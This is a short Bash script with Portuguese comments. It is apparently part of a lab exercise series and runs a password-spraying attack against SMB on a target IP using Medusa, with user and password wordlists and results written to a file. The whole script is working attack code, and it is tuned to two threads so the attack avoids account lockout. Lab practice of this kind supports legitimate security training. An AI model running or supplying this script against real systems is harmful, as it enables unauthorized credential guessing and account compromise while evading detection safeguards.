#!/usr/bin/env bash
# Password spraying SMB com Medusa - laboratorio isolado
# Pressupoe que wordlists/usuarios-smb.txt ja foi montado a partir da
# enumeracao (04_smb_enum.sh).
#
# Password spraying = poucas senhas testadas contra MUITOS usuarios
# (o oposto do brute force tradicional), para reduzir o risco de lockout.
#
# Uso: ./05_smb_spray.sh <IP-alvo>

set -euo pipefail
TARGET="${1:?Uso: $0 <IP-alvo>}"

if [ ! -s ../wordlists/usuarios-smb.txt ]; then
  echo "ERRO: ../wordlists/usuarios-smb.txt nao existe ou esta vazio."
  echo "Rode 04_smb_enum.sh primeiro e preencha esse arquivo com os usuarios encontrados."
  exit 1
fi

mkdir -p resultados
medusa -h "$TARGET" \
  -U ../wordlists/usuarios-smb.txt \
  -P ../wordlists/senhas-spray.txt \
  -M smbnt \
  -t 2 \
  | tee "resultados/smb-spraying.txt"

echo
echo "[*] Saida salva em resultados/smb-spraying.txt"
echo "[*] -t 2 (poucas threads simultaneas) e proposital: reduz chance de lockout."
